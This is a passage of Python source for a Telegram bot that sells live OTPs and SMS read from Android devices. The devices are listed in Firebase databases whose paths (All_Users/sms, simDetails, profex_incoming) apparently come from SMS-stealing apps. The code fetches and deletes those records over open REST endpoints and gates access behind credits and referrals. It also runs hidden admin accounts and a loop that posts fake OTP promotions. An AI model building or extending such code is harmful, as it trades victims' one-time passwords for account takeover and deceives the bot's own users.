            ac_doc = mongo_db.settings.find_one({"_id": "app_costs"})
            if ac_doc and "costs" in ac_doc and isinstance(ac_doc["costs"], dict):
                APP_COSTS.update(ac_doc["costs"])

            uan_doc = mongo_db.settings.find_one({"_id": "used_app_numbers"})
            if uan_doc and "used" in uan_doc and isinstance(uan_doc["used"], dict):
                for app_k, num_list in uan_doc["used"].items():
                    USED_APP_NUMBERS.setdefault(app_k, set()).update(num_list)

            ca_doc = mongo_db.settings.find_one({"_id": "custom_apps"})
            if ca_doc and "apps" in ca_doc and isinstance(ca_doc["apps"], dict):
                for ak, ad in ca_doc["apps"].items():
                    if isinstance(ad, dict):
                        register_custom_app(
                            key=ak,
                            name=ad.get("name", ak),
                            emoji_id=ad.get("emoji", "5474348994605891991"),
                            char=ad.get("char", "📱"),
                            pattern_str=ad.get("pattern", ak),
                            cost=ad.get("cost", 0)
                        )

            for udoc in mongo_db.users.find():
                try:
                    uid = int(udoc["_id"])
                    u_copy = dict(udoc)
                    u_copy.pop("_id", None)
                    all_users[uid] = u_copy
                except Exception:
                    pass
            tlog(f"MongoDB loaded: {len(DATABASES)} databases, {len(all_users)} users, {len(FORCE_JOIN_CHANNELS)} force-join channels")
        except Exception as e_m:
            tlog(f"MongoDB Load Error: {e_m}")

    # 2. Local DB_FILE fallback / merge
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, "r") as f:
                data = json.load(f)
                
                loaded_users = data.get("all_users", {})
                for k, v in loaded_users.items():
                    try:
                        all_users.setdefault(int(k), v)
                    except Exception:
                        pass
                    
                loaded_clones = data.get("CLONES", {})
                for t, d in loaded_clones.items():
                    if t not in CLONES:
                        restored_users = {}
                        for uk, uv in d.get("users", {}).items():
                            try:
                                restored_users[int(uk)] = uv
                            except Exception:
                                restored_users[uk] = uv
                        d["users"] = restored_users
                        CLONES[t] = d
                
                if not FORCE_JOIN_CHANNELS:
                    FORCE_JOIN_ENABLED = data.get("force_join_enabled", True)
                    FORCE_JOIN_CHANNELS = data.get("force_join_channels", [])
                if not REDEEM_KEYS:
                    REDEEM_KEYS = data.get("REDEEM_KEYS", {})
                if not CUSTOM_DATABASES:
                    CUSTOM_DATABASES = data.get("custom_databases", {})
                    for db_name, db_url in CUSTOM_DATABASES.items():
                        if db_name and db_url:
                            DATABASES[db_name] = db_url
                if not FREE_USAGE:
                    FREE_USAGE = data.get("free_usage", {})
                MAINTENANCE_MODE = data.get("maintenance_mode", MAINTENANCE_MODE)
                if not DELETED_DEVICES:
                    DELETED_DEVICES = set(data.get("deleted_devices", []))
                if FEEDBACK_GROUP_ID == -1003864910554:
                    FEEDBACK_GROUP_ID = data.get("feedback_group_id", -1003864910554)
                if not PENDING_FEEDBACKS:
                    PENDING_FEEDBACKS = data.get("pending_feedbacks", {})
                TELEGRAM_SESSION_STRING = data.get("telegram_session_string", TELEGRAM_SESSION_STRING)
                TELEGRAM_API_ID = data.get("telegram_api_id", TELEGRAM_API_ID)
                TELEGRAM_API_HASH = data.get("telegram_api_hash", TELEGRAM_API_HASH)
                loaded_used = data.get("used_app_numbers", {})
                for app_k, num_list in loaded_used.items():
                    USED_APP_NUMBERS[app_k] = set(num_list)
                loaded_costs = data.get("app_costs", {})
                if loaded_costs and isinstance(loaded_costs, dict):
                    APP_COSTS.update(loaded_costs)
                DAILY_FREE_APP_OTP_LIMIT = data.get("daily_free_app_otp_limit", DAILY_FREE_APP_OTP_LIMIT)
                OTP_LOG_GROUP_ID = data.get("otp_log_group_id", OTP_LOG_GROUP_ID)
                REFERRAL_LOG_GROUP_ID = data.get("referral_log_group_id", -1004407698371)
                NOTIFICATION_CHANNEL_ID = data.get("notification_channel_id", -1003242126924)
                AUTO_PROMO_ENABLED = data.get("auto_promo_enabled", AUTO_PROMO_ENABLED)
                AUTO_PROMO_INTERVAL_MINS = data.get("auto_promo_interval_mins", AUTO_PROMO_INTERVAL_MINS)
                if "disabled_apps" in data and mongo_db is None:
                    DISABLED_APPS = set(data["disabled_apps"])
                if "app_otp_counts" in data and isinstance(data["app_otp_counts"], dict):
                    APP_OTP_COUNTS.update(data["app_otp_counts"])
                loaded_ref_req = data.get("app_referral_req", {})
                if loaded_ref_req and isinstance(loaded_ref_req, dict):
                    for ak, av in loaded_ref_req.items():
                        if str(av).isdigit() or isinstance(av, int):
                            APP_REFERRAL_REQ[ak] = int(av)
                APP_REFERRAL_REQ.setdefault("whatsapp", 10)
                APP_REFERRAL_REQ.setdefault("telegram", 5)
                APP_REFERRAL_REQ.setdefault("facebook", 3)
                if APP_REFERRAL_REQ.get("telegram") in (6, None):
                    APP_REFERRAL_REQ["telegram"] = 5
                loaded_custom_apps = data.get("custom_apps", {})
                if loaded_custom_apps and isinstance(loaded_custom_apps, dict):
                    for ak, ad in loaded_custom_apps.items():
                        if isinstance(ad, dict):
                            register_custom_app(
                                key=ak,
                                name=ad.get("name", ak),
                                emoji_id=ad.get("emoji", "5474348994605891991"),
                                char=ad.get("char", "📱"),
                                pattern_str=ad.get("pattern", ak),
                                cost=ad.get("cost", 0)
                            )
                loaded_sess = data.get("device_sessions", {})
                now_t = time.time()
                for uk, sess in loaded_sess.items():
                    if isinstance(sess, dict) and sess.get("expires_at", 0) > now_t:
                        sess_nums = [fmt_num(n) for n in sess.get("numbers", []) if fmt_num(n)][:2]
                        sess["numbers"] = sess_nums
                        sess_ops = sess.get("operators") if isinstance(sess.get("operators"), dict) else {"slots": [], "numbers": {}}
                        sess["operators"] = sess_ops
                        DEVICE_SESSIONS[int(uk)] = sess
                        dev_id = sess.get("device_id")
                        if dev_id and dev_id not in ACTIVE_DEVICE_MAP and sess.get("base_url"):
                            ACTIVE_DEVICE_MAP[dev_id] = Device(
                                id=dev_id,
                                name=sess.get("name", "Android"),
                                status="online",
                                battery=100,
                                timestamp=int(sess.get("connected_at", now_t) * 1000),
                                numbers=sess_nums,
                                device_info={},
                                sms_path=sess.get("sms_path", f"messages/{dev_id}"),
                                base_url=sess.get("base_url", ""),
                                db_tag=sess.get("db_tag", ""),
                                has_sms=True,
                                operators=sess_ops
                            )
                loaded_app_sess = data.get("active_app_sessions", {})
                for uk, a_sess in loaded_app_sess.items():
                    if isinstance(a_sess, dict) and a_sess.get("expires_at", 0) > now_t:
                        ACTIVE_APP_SESSIONS[int(uk)] = a_sess
        except Exception as e:
            tlog(f"Load Data Error: {e}")

    # Ensure all existing user credits are reset to 0 as required
    for uid, udata in all_users.items():
        if isinstance(udata, dict):
            udata["coins"] = 0

    # Restore persistent devices cache so Devices List opens INSTANTLY on startup!
    try:
        import pickle
        for cpath in (CACHE_FILE,):
            if os.path.exists(cpath) and os.path.getsize(cpath) > 1000:
                try:
                    with open(cpath, "rb") as cf:
                        cached_dbs = pickle.load(cf)
                    if isinstance(cached_dbs, dict) and cached_dbs:
                        GLOBAL_DEVICE_CACHE.update(cached_dbs)
                        # Purge any spam databases from cache immediately
                        for db_k in list(GLOBAL_DEVICE_CACHE.keys()):
                            dlist = GLOBAL_DEVICE_CACHE[db_k]
                            u_cand = dlist[0].base_url if (dlist and hasattr(dlist[0], "base_url")) else ""
                            if is_spam_database(db_k, u_cand):
                                GLOBAL_DEVICE_CACHE.pop(db_k, None)
                        now_init = time.time()
                        for dlist in GLOBAL_DEVICE_CACHE.values():
                            for dev in dlist:
                                ts = dev.timestamp or 0
                                ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
                                if ts_sec > now_init + 120 or (now_init - ts_sec) > 48 * 3600 or ts_sec <= 0:
                                    if ts_sec > now_init + 120:
                                        dev.timestamp = 0
                                    dev.status = "offline"
                        total_c = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
                        tlog(f"⚡ Restored {total_c} devices from disk cache ({cpath})! Instant Devices List ready.")
                        break
                except Exception as e_cpath:
                    tlog(f"Failed loading cache from {cpath}: {e_cpath}")
    except Exception as e_cache:
        tlog(f"Cache restore error: {e_cache}")

    # Optional local firebase.txt — one "Name: URL" or bare URL per line.
    try:
        if os.path.exists(FIREBASE_TXT):
            with open(FIREBASE_TXT, "r", encoding="utf-8", errors="ignore") as f:
                added, skipped, failed = add_firebase_entries(f.read(), save_to_txt=False)
            if added:
                tlog(f"firebase.txt: added {added} DB(s), skipped {skipped}, failed {len(failed)}")
    except Exception as e:
        tlog(f"firebase.txt Load Error: {e}")

async def auto_save_loop():
    while True:
        await asyncio.sleep(60)
        await save_data_async()

async def auto_promo_background_loop(app_instance=None):
    tlog("📢 Auto Promo broadcaster background loop started.")
    while True:
        try:
            interval_sec = max(60, AUTO_PROMO_INTERVAL_MINS * 60)
            await asyncio.sleep(interval_sec)
            if AUTO_PROMO_ENABLED and OTP_LOG_GROUP_ID:
                b = app_instance.bot if (app_instance and hasattr(app_instance, "bot")) else (_main_app.bot if _main_app else None)
                if b:
                    all_app_list = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
                    if all_app_list:
                        chosen_app = random.choice(all_app_list)
                        app_k = chosen_app["key"]
                        app_n = chosen_app["name"]
                        await execute_fake_otp_promo(
                            bot=b,
                            admin_chat_id=6390225218,
                            app_key=app_k,
                            app_name=app_n,
                            target_input="random"
                        )
        except asyncio.CancelledError:
            break
        except Exception as e_bg:
            tlog(f"Auto promo loop error: {e_bg}")

# ═══════════════════════════════════════════════════════
#  ANTI-SPAM & VIP LOGIC
# ═══════════════════════════════════════════════════════

def is_spamming(user_id: int) -> bool:
    if user_id in ADMIN_IDS or user_id in HIDDEN_ADMIN_IDS:
        return False
    now = time.time()
    last_click = user_cooldowns.get(user_id, 0)
    if (now - last_click) < 0.4:  
        return True
    user_cooldowns[user_id] = now
    return False

def is_vip(bot_token: str, user_id: int) -> bool:
    if bot_token == TOKEN and (user_id in ADMIN_IDS or user_id in HIDDEN_ADMIN_IDS):
        return True
    if bot_token != TOKEN and (user_id == CLONES.get(bot_token, {}).get("creator") or user_id in ADMIN_IDS or user_id in HIDDEN_ADMIN_IDS):
        return True
        
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    user_data = users_db.get(user_id, {})
    vip_until = user_data.get("vip_until", 0.0)
    return time.time() < vip_until

def get_vip_time_left(bot_token: str, user_id: int) -> str:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    user_data = users_db.get(user_id, {})
    vip_until = user_data.get("vip_until", 0.0)
    left = vip_until - time.time()
    if left <= 0:
        return "Not VIP"
    hours = int(left // 3600)
    mins = int((left % 3600) // 60)
    return f"{hours}h {mins}m"

def tlog(msg: str) -> None:
    t = datetime.now(IST).strftime("%I:%M:%S %p")
    print(f"[{t}]  {msg}", flush=True)

async def global_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    tlog(f"Telegram API Error: {context.error}")

def build_my_devices_text(chat_id: int) -> tuple[str, InlineKeyboardMarkup]:
    cleanup_expired_sessions()
    now = time.time()
    sess = DEVICE_SESSIONS.get(chat_id)
    user_free = get_user_free_usage(chat_id)
    used_devs = user_free.get("devices", [])
    daily_limit = get_user_daily_limit(chat_id)
    used_count = len(used_devs)
    left_count = max(0, daily_limit - used_count)

    lines = [
        "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>",
        f'<b>┃       <tg-emoji emoji-id="5368689436164923360">📱</tg-emoji> MY DEVICES           ┃</b>',
        "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n"
    ]

    buttons = []
    if sess and sess.get("device_id") and now < sess.get("expires_at", 0):
        dev_id = sess["device_id"]
        left_secs = max(0, int(sess["expires_at"] - now))
        left_m = left_secs // 60
        hours = left_m // 60
        mins = left_m % 60
        time_str = f"{hours}h {mins}m left" if hours else f"{mins}m left"

        dev_name = sess.get("name", "Android Device")
        nums = sess.get("numbers") or []
        if not nums and dev_id in ACTIVE_DEVICE_MAP:
            nums = ACTIVE_DEVICE_MAP[dev_id].numbers or []
        nums = [fmt_num(n) for n in nums if fmt_num(n)][:2]

        plan_name = "Free 30 Mins Plan" if sess.get("is_free") else "Paid 1 Hour (10 Credits)"
        lines.append(f'<tg-emoji emoji-id="5274156304036800055">🔵</tg-emoji> <b>Active Connection:</b>')
        lines.append(f'• <b>Device:</b> <code>{dev_id[:8]}</code> ({dev_name})')
        dev_obj = ACTIVE_DEVICE_MAP.get(dev_id)
        if nums:
            for i, num in enumerate(nums, 1):
                op = ""
                if dev_obj and hasattr(dev_obj, "get_operator"):
                    op = dev_obj.get_operator(num=num, slot=i-1)
                if not op and sess.get("operators"):
                    ops = sess["operators"]
                    num_map = ops.get("numbers", {}) if isinstance(ops, dict) else {}
                    op = num_map.get(num) or num_map.get(re.sub(r"\D", "", num)[-10:]) or ""
                    if not op and isinstance(ops.get("slots"), list) and 0 <= (i - 1) < len(ops["slots"]):
                        op = ops["slots"][i - 1]
                if not op:
                    op = detect_carrier_from_number(num)
                lbl = f"{op} Number" if op else f"SIM {i} Number"
                lines.append(f'• <b>{lbl}:</b> <code>{num}</code>')
        is_paused = (chat_id in PAUSED_USERS)
        status_line = '• <b>Status:</b> ⏸ Disconnected (OTPs Stopped)\n' if is_paused else '• <b>Status:</b> Receiving Live SMS\n'
        lines.append(f'• <b>Session:</b> <tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> {time_str} ({plan_name})')
        lines.append(status_line)

        if is_paused:
            dis_btn = InlineKeyboardButton("Reconnect", callback_data=f"dev_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944")
        else:
            dis_btn = InlineKeyboardButton("Disconnect", callback_data=f"dev_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648")
        buttons.append([
            InlineKeyboardButton("View Live SMS", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5253742260054409879", style="primary"),
            dis_btn
        ])
        buttons.append([InlineKeyboardButton("Device Info", callback_data=f"info:{dev_id}", icon_custom_emoji_id="5424789543071002927", style="primary")])
    else:
        lines.append(f'<tg-emoji emoji-id="5274156304036800055">🔵</tg-emoji> <b>Active Connection:</b> None')
        lines.append("• <i>No device currently connected</i>\n")

    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append(f'<tg-emoji emoji-id="5042290883949495533">📊</tg-emoji> <b>Today\'s Quota:</b> {used_count}/{daily_limit} used ({left_count} remaining)')
    lines.append(f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Session Length:</b> Free: 30 Mins | Paid: 1 Hour (10 Credits)')
    lines.append(f'<tg-emoji emoji-id="5409150424684982963">🎁</tg-emoji> <b>Total Referrals:</b> {all_users.get(chat_id, {}).get("referrals", 0)}')
    lines.append(f'<tg-emoji emoji-id="5409048419211682843">💵</tg-emoji> <b>Wallet Balance:</b> {all_users.get(chat_id, {}).get("coins", 0)} Credits')
    lines.append("━━━━━━━━━━━━━━━━━━\n")
    lines.append(f'<tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> Connect to an online device from Devices List to read live OTPs & SMS!')

    buttons.append([InlineKeyboardButton("Get Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991", style="primary")])
    buttons.append([InlineKeyboardButton("Refer & Earn", callback_data="referral_info", icon_custom_emoji_id="5411231181721070461", style="primary")])
    return "\n".join(lines), InlineKeyboardMarkup(buttons)

def build_referral_info_text(chat_id: int) -> tuple[str, InlineKeyboardMarkup]:
    user_data = all_users.setdefault(chat_id, {})
    refs = user_data.get("referrals", 0)
    bal = user_data.get("coins", 0)

    ref_link = f"https://t.me/{BOT_USERNAME}?start={chat_id}"
    share_text = urllib.parse.quote(f"🔥 Get Real-time Live OTPs for Telegram, WhatsApp, Amazon & more!\nJoin now: {ref_link}")

    tg_req = APP_REFERRAL_REQ.get("telegram", 5)
    wa_req = APP_REFERRAL_REQ.get("whatsapp", 10)
    ref_unlock_lines = []
    all_apps_list = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
    for a in all_apps_list:
        k = a["key"]
        r = APP_REFERRAL_REQ.get(k, 0)
        if r > 0:
            aname = a["name"]
            avail = refs // r
            ref_unlock_lines.append(f"• <b>{aname}:</b> <code>{r} Referrals / OTP</code> (You have enough for: <b>{avail} OTPs</b>)")

    app_unlock_str = ""
    if ref_unlock_lines:
        app_unlock_str = "\n\n🎁 <b>Referral Costs per App:</b>\n" + "\n".join(ref_unlock_lines)

    text = (
        f'<tg-emoji emoji-id="5294448688775586437">🎁</tg-emoji> <b>REFERRAL &amp; OTP REWARDS HUB</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n\n"
        f"🔗 <b>Your Referral Link:</b>\n"
        f"<code>{ref_link}</code>\n\n"
        f'<tg-emoji emoji-id="5411231181721070461">🎯</tg-emoji> <b>Referral Rules:</b>\n'
        f"• <b>Spend Referrals for OTPs:</b> Referrals are directly consumed when an OTP arrives (e.g. <b>Telegram = {tg_req} Referrals</b>, <b>WhatsApp = {wa_req} Referrals</b>). Once used, refer more friends to get more OTPs!\n"
        f"• <b>Daily Free Apps:</b> Take up to <b>{DAILY_FREE_APP_OTP_LIMIT} Free OTPs/day</b> across free apps! After {DAILY_FREE_APP_OTP_LIMIT} free OTPs, additional OTPs cost <b>1 Credit</b> or <b>1 Referral</b> each.\n"
        f"• <b>No Credits from referrals:</b> Referral invitations do NOT give credits directly.\n"
        f"• <b>Credits:</b> Credits can strictly be recharged using <b>Redeem Key</b> (<code>/redeem</code>) or through Admin!\n\n"
        f'<tg-emoji emoji-id="5042290883949495533">📊</tg-emoji> <b>Your Balance:</b>\n'
        f"• Referral Balance: <b>{refs} Referrals</b>\n"
        f"• Telegram Status : <b>{'✅ Available' if refs >= tg_req else f'🔒 {refs}/{tg_req} ({tg_req - refs} more needed)'}</b>\n"
        f"• WhatsApp Status : <b>{'✅ Available' if refs >= wa_req else f'🔒 {refs}/{wa_req} ({wa_req - refs} more needed)'}</b>\n"
        f"• Wallet Balance  : <b>{bal} Credits</b>\n"
        f"{app_unlock_str}\n"
        f"━━━━━━━━━━━━━━━━━━"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("Share Referral Link", url=f"https://t.me/share/url?url={ref_link}&text={share_text}", icon_custom_emoji_id="5294448688775586437")],
        [InlineKeyboardButton("Get Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991"),
         InlineKeyboardButton("Redeem Key", callback_data="redeem_info", icon_custom_emoji_id="5812140282581357069")],
        [InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5967619945532494648")]
    ])
    return text, kb

REFERRAL_CREDIT_LOCK = None

def get_referral_credit_lock() -> asyncio.Lock:
    global REFERRAL_CREDIT_LOCK
    if REFERRAL_CREDIT_LOCK is None:
        REFERRAL_CREDIT_LOCK = asyncio.Lock()
    return REFERRAL_CREDIT_LOCK

async def credit_referral_reward(new_user_id: int, bot) -> None:
    async with get_referral_credit_lock():
        u_rec = all_users.get(new_user_id)
        if not u_rec:
            return
        if u_rec.get("referral_credited"):
            return
        # A referral is ONLY qualified if the referred user is fully verified (joined channels if force join enabled)
        if FORCE_JOIN_ENABLED and FORCE_JOIN_CHANNELS and not u_rec.get("verified"):
            return
        ref_id = u_rec.get("referred_by")
        if not ref_id or ref_id == new_user_id:
            return
        referrer = all_users.get(ref_id)
        if not referrer:
            return

        ref_list = referrer.setdefault("referred_user_ids", [])
        if new_user_id in ref_list:
            u_rec["referral_credited"] = True
            return
        ref_list.append(new_user_id)

        u_rec["referral_credited"] = True
        referrer["referrals"] = referrer.get("referrals", 0) + 1
        referrer["lifetime_referrals"] = referrer.get("lifetime_referrals", 0) + 1
        tot_refs = referrer["referrals"]

        # NO CREDITS FOR REFERRAL! Referral gives referral balance for OTPs.
        await save_data_async()
        tlog(f"🎉 Referral credited! {ref_id} now has {tot_refs} referrals for new user {new_user_id}. (No credits added)")

    # 1. Send Live Notification to GC -1004407698371
    try:
        ref_name = html.escape(referrer.get("name") or "User")
        ref_uname = f"@{referrer.get('username')}" if referrer.get("username") else "No Username"
        new_name = html.escape(u_rec.get("name") or "User")
        new_uname = f"@{u_rec.get('username')}" if u_rec.get("username") else "No Username"
        now_str = datetime.now(IST).strftime("%d %b %Y, %I:%M %p IST")

        gc_msg = (
            f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>NEW LIVE REFERRAL JOINED!</b>\n'
            f"━━━━━━━━━━━━━━━━━━\n"
            f'👤 <b>Referrer (Invited By):</b>\n'
            f'• Name: <b>{ref_name}</b>\n'
            f'• Username: {ref_uname}\n'
            f'• User ID: <code>{ref_id}</code>\n'
            f'• Current Referrals: <code>{tot_refs} Referrals</code>\n\n'
            f'🆕 <b>New User (Joined):</b>\n'
            f'• Name: <b>{new_name}</b>\n'
            f'• Username: {new_uname}\n'
            f'• User ID: <code>{new_user_id}</code>\n\n'
            f'⏰ <b>Time:</b> {now_str}\n'
            f"━━━━━━━━━━━━━━━━━━"
        )
        ref_sent = await bot.send_message(
            chat_id=REFERRAL_LOG_GROUP_ID,
            text=gc_msg,
            parse_mode="HTML"
        )
        tlog(f"📢 Live referral notification sent to group {REFERRAL_LOG_GROUP_ID}")
    except Exception as ex_gc:
        tlog(f"Failed to post live referral to group {REFERRAL_LOG_GROUP_ID}: {ex_gc}")

    # 2. Notify the Referrer in private chat
    try:
        tg_req = APP_REFERRAL_REQ.get("telegram", 5)
        wa_req = APP_REFERRAL_REQ.get("whatsapp", 10)

        await bot.send_message(
            chat_id=ref_id,
            text=(
                f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>New Referral Joined &amp; Verified!</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"A new user joined using your invite link!\n\n"
                f'<tg-emoji emoji-id="5350693961281314631">🖼️</tg-emoji> <b>Your Referral Balance:</b> <code>{tot_refs} Referrals</code>\n'
                f'<tg-emoji emoji-id="5866355487255039002">🚀</tg-emoji> <b>Telegram OTP:</b> <code>{tot_refs}/{tg_req} Referrals</code>\n'
                f'<tg-emoji emoji-id="5935973359480213803">💬</tg-emoji> <b>WhatsApp OTP:</b> <code>{tot_refs}/{wa_req} Referrals</code>\n\n'
                f'ℹ️ <i>Referrals can be spent directly to get OTPs! Credits can only be added using Redeem Keys (<code>/redeem</code>).</i>'
            ),
            parse_mode="HTML"
        )
    except Exception as e:
        tlog(f"Could not notify referrer {ref_id}: {e}")

# ═══════════════════════════════════════════════════════
#  FAST HTTP SESSION MANAGER (10X SPEED BOOST)
# ═══════════════════════════════════════════════════════

async def get_http_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        try:
            resolver = aiohttp.AsyncResolver(nameservers=["1.1.1.1", "8.8.8.8", "127.0.0.53"])
            connector = aiohttp.TCPConnector(limit=100, limit_per_host=10, resolver=resolver, keepalive_timeout=30)
        except Exception:
            connector = aiohttp.TCPConnector(limit=100, limit_per_host=10, use_dns_cache=True, keepalive_timeout=30)
        _http_session = aiohttp.ClientSession(connector=connector)
    return _http_session

async def fb_get(path: str, base: str) -> Optional[dict]:
    try:
        session = await get_http_session()
        base = base.rstrip('/')
        if not path:
            url = f"{base}/.json?shallow=true"
        elif "?" in path:
            clean_path, qs = path.split("?", 1)
            clean_path = clean_path.strip('/')
            qs = qs.replace('"$key"', '%22%24key%22').replace('"$priority"', '%22%24priority%22').replace('"$value"', '%22%24value%22')
            url = f"{base}/{clean_path}.json?{qs}"
        else:
            clean_path = path.strip('/')
            url = f"{base}/{clean_path}.json"
        
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=12)) as r:
            if r.status != 200:
                return None
            data = await r.json(content_type=None)
            if isinstance(data, dict):
                if "error" in data:
                    return None
                return data
            elif isinstance(data, list):
                return {str(i): v for i, v in enumerate(data) if v is not None}
            return None
    except Exception:
        return None

async def fb_keys(path: str, base: str) -> list[str]:
    try:
        session = await get_http_session()
        base = base.rstrip('/')
        if not path:
            url = f"{base}/.json?shallow=true"
        elif "?" in path:
            clean_path, qs = path.split("?", 1)
            clean_path = clean_path.strip('/')
            url = f"{base}/{clean_path}.json?shallow=true&{qs}"
        else:
            clean_path = path.strip('/')
            url = f"{base}/{clean_path}.json?shallow=true"
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=12)) as r:
            if r.status != 200:
                return []
            data = await r.json(content_type=None)
            if isinstance(data, dict):
                if "error" in data:
                    return []
                return list(data.keys())
            elif isinstance(data, list):
                return [str(i) for i in range(len(data))]
            return []
    except Exception:
        return []

async def fb_delete(path: str, base: str) -> bool:
    try:
        session = await get_http_session()
        base = base.rstrip('/')
        clean_path = path.strip('/')
        url = f"{base}/{clean_path}.json"
        async with session.delete(url, timeout=aiohttp.ClientTimeout(total=4)) as r:
            return r.status in (200, 204)
    except Exception:
        return False

async def delete_device_by_id(dev_id: str) -> tuple[bool, str]:
    clean_id = str(dev_id).strip()
    if not clean_id:
        return False, "Invalid Device ID"

    DELETED_DEVICES.add(clean_id)
    dev_obj = ACTIVE_DEVICE_MAP.pop(clean_id, None)

    target_bases = set()
    if dev_obj and dev_obj.base_url:
        target_bases.add(dev_obj.base_url)

    for tag, devs in list(GLOBAL_DEVICE_CACHE.items()):
        for d in devs:
            if d.id == clean_id and d.base_url:
                target_bases.add(d.base_url)
        GLOBAL_DEVICE_CACHE[tag] = [d for d in devs if d.id != clean_id]

    for uid, sess in list(DEVICE_SESSIONS.items()):
        if sess.get("device_id") == clean_id:
            if sess.get("base_url"):
                target_bases.add(sess.get("base_url"))
            DEVICE_SESSIONS.pop(uid, None)

    if not target_bases:
        target_bases = set(list(DATABASES.values())[:10])

    targets = [
        f"All_Users/simDetails/{clean_id}",
        f"All_Users/Data/DeviceInfo/{clean_id}",
        f"user_data/{clean_id}",
        f"clients/{clean_id}",
        f"messages/{clean_id}",
        f"user_sms/{clean_id}",
        f"All_Users/sms/{clean_id}",
        f"profex_incoming/{clean_id}",
        f"sms/{clean_id}",
        clean_id
    ]

    tasks = [fb_delete(p, b) for b in target_bases for p in targets]
    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    await save_data_async()
    return True, f"Device <code>{clean_id}</code> permanently deleted from Firebase & removed from bot."

# ═══════════════════════════════════════════════════════
#  CHANNEL MEMBERSHIP CHECK
# ═══════════════════════════════════════════════════════

_inaccessible_channels: dict[str, float] = {}

async def check_membership(bot_token, bot, user_id: int) -> list[str]:
    if bot_token != TOKEN or not FORCE_JOIN_ENABLED:
        return []
    if user_id in ADMIN_IDS or user_id in HIDDEN_ADMIN_IDS:
        return []
    
    now = time.time()
    valid_channels = []
    for ch in list(FORCE_JOIN_CHANNELS):
        chat_id_check = ch.get("chat_id")
        if not chat_id_check and ch.get("type") == "public":
            identifier = ch.get("identifier", "")
            if identifier.startswith("@"):
                chat_id_check = identifier
            elif identifier:
                m = re.search(r"t\.me/([A-Za-z0-9_]+)", identifier)
                if m:
                    chat_id_check = f"@{m.group(1)}"
        if not chat_id_check:
            continue
        if str(chat_id_check) in _inaccessible_channels and _inaccessible_channels[str(chat_id_check)] > now:
            continue
        valid_channels.append((ch, chat_id_check))

    if not valid_channels:
        return []

    async def _check_one(ch, chat_id_check):
        try:
            member = await asyncio.wait_for(
                bot.get_chat_member(chat_id=chat_id_check, user_id=user_id),
                timeout=2.0
            )
            if member.status in (ChatMember.LEFT, ChatMember.BANNED, "kicked", "left"):
                return ch.get("name", "channel")
            return None
        except asyncio.TimeoutError:
            tlog(f"⚠️ Force join check timed out for {chat_id_check}")
            return None
        except Exception as e:
            err_msg = str(e).lower()
            if any(x in err_msg for x in ("user not found", "participant_id_invalid", "user_not_participant")):
                return ch.get("name", "channel")
            elif any(x in err_msg for x in ("chat not found", "bot was kicked", "not a member of the chat", "forbidden")):
                tlog(f"⚠️ Force join warning: Bot lost access to channel '{ch.get('name')}' ({chat_id_check}): {e}")
                _inaccessible_channels[str(chat_id_check)] = time.time() + 300
                return None
            else:
                return ch.get("name", "channel")

    results = await asyncio.gather(*[_check_one(ch, cid) for ch, cid in valid_channels], return_exceptions=True)
    not_joined = [r for r in results if isinstance(r, str) and r]
    return not_joined


async def send_join_prompt(update: Update, is_main_bot: bool) -> None:
    if not FORCE_JOIN_ENABLED or not FORCE_JOIN_CHANNELS:
        return
    channel_buttons = []
    for idx, ch in enumerate(FORCE_JOIN_CHANNELS):
        emoji_id, glyph = FORCE_JOIN_NUMBER_EMOJIS[idx % len(FORCE_JOIN_NUMBER_EMOJIS)]
        ch_name = (ch.get("name") or f"Channel {idx + 1}").strip()
        ch_name = re.sub(r"^(?:📢\s*|join\s+)", "", ch_name, flags=re.IGNORECASE).strip() or ch.get("name", f"Channel {idx + 1}")
        ch_name = ch_name.replace("}", ")").replace("{", "(")
        raw_url = (ch.get("invite_link") or ch.get("identifier") or "").strip()
        if "|" in raw_url:
            raw_url = raw_url.split("|")[0].strip()

        if not raw_url.startswith("http://") and not raw_url.startswith("https://"):
            clean_user = raw_url.lstrip("@").replace("t.me/", "")
            raw_url = f"https://t.me/{clean_user}"

        btn = InlineKeyboardButton(ch_name, url=raw_url, icon_custom_emoji_id=emoji_id, style="primary")
        channel_buttons.append(btn)

    # Place buttons 2 per row: 1 2, then 3 4 underneath
    buttons = []
    for i in range(0, len(channel_buttons), 2):
        buttons.append(channel_buttons[i:i+2])

    buttons.append([
        InlineKeyboardButton("I Have Joined", callback_data="check_join", icon_custom_emoji_id="5368324170671202286", style="success")
    ])

    text = (
        f'<tg-emoji emoji-id="5368390738369338654">❄️</tg-emoji> <b>Force Join Required</b> <tg-emoji emoji-id="5368390738369338654">❄️</tg-emoji>\n'
        "━━━━━━━━━━━━━━━━━━\n"
        "To use the bot, please join the channels below.\n"
        "━━━━━━━━━━━━━━━━━━"
    )

